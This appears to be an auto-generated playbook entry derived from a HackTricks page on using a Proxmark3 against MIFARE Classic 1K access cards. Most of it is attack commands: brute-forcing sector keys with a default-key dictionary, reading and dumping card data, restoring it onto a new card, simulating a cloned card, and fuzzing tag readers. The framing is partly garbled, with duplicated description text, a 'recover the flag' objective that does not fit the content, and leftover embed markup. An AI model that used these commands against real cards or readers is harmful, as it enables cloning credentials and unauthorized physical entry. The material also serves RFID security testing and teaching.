# Proxmark 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EC24F9B600023BD1`
> Repository: shishirsub10/hacktricks
> Original path: todo/radio-hacking/proxmark-3.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/todo/radio-hacking/proxmark-3.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `prng`
**Platform:** Unknown
**Difficulty:** 

## Description

The first thing you need to do is to have a Proxmark3 and install the software and it's dependencies.

## Concept

The first thing you need to do is to have a Proxmark3 and install the software and it's dependencies.

## Objective

Reproduce the documented solution for Proxmark 3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Attacking MIFARE Classic 1KB
- Raw Commands
- Scripts

## Phases

### exploitation: Attacking MIFARE Classic 1KB

It has 16 sectors, each of them has 4 blocks and each block contains 16B. The UID is in sector 0 block 0 (and can't be altered).\ To access each sector you need 2 keys (A and B) which are stored in block 3 of each sector (sector trailer). The sector trailer also stores the access bits that give the read and write permissions on each block using the 2 keys.\ 2 keys are useful to give permissions to read if you know the first one and write if you know the second one (for example). Several attacks

```bash
proxmark3> hf mf #List attacks

proxmark3> hf mf chk *1 ? t ./client/default_keys.dic #Keys bruteforce
proxmark3> hf mf fchk 1 t # Improved keys BF

proxmark3> hf mf rdbl 0 A FFFFFFFFFFFF # Read block 0 with the key
proxmark3> hf mf rdsc 0 A FFFFFFFFFFFF # Read sector 0 with the key

proxmark3> hf mf dump 1 # Dump the information of the card (using creds inside dumpkeys.bin)
proxmark3> hf mf restore # Copy data to a new card
proxmark3> hf mf eload hf-mf-B46F6F79-data # Simulate card using dump
proxmark3> hf mf sim *1 u 8c61b5b4 # Simulate card using memory

proxmark3> hf mf eset 01 000102030405060708090a0b0c0d0e0f # Write those bytes to block 1
proxmark3> hf mf eget 01 # Read block 1
proxmark3> hf mf wrbl 01 B FFFFFFFFFFFF 000102030405060708090a0b0c0d0e0f # Write to the card
```

### analysis: Raw Commands

IoT systems sometimes use nonbranded or noncommercial tags. In this case, you can use Proxmark3 to send custom raw commands to the tags. With this information you could try to search information about the card and about the way to communicate with it. Proxmark3 allows to send raw commands like: hf 14a raw -p -b 7 26

```bash
proxmark3> hf search UID : 80 55 4b 6c ATQA : 00 04
SAK : 08 [2]
TYPE : NXP MIFARE CLASSIC 1k | Plus 2k SL1
  proprietary non iso14443-4 card found, RATS not supported
  No chinese magic backdoor command detected
  Prng detection: WEAK
  Valid ISO14443A Tag Found - Quiting Search
```

### analysis: Scripts

The Proxmark3 software comes with a preloaded list of automation scripts that you can use to perform simple tasks. To retrieve the full list, use the script list command. Next, use the script run command, followed by the script’s name: You can create a script to fuzz tag readers, so copying the data of a valid card just write a Lua script that randomize one or more random bytes and check if the reader crashes with any iteration. Try Hard Security Group {% embed url="https://discord.gg/tryhardsec

Documented artifact:
proxmark3> script run mfkeys

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `todo/radio-hacking/proxmark-3.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/todo/radio-hacking/proxmark-3.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
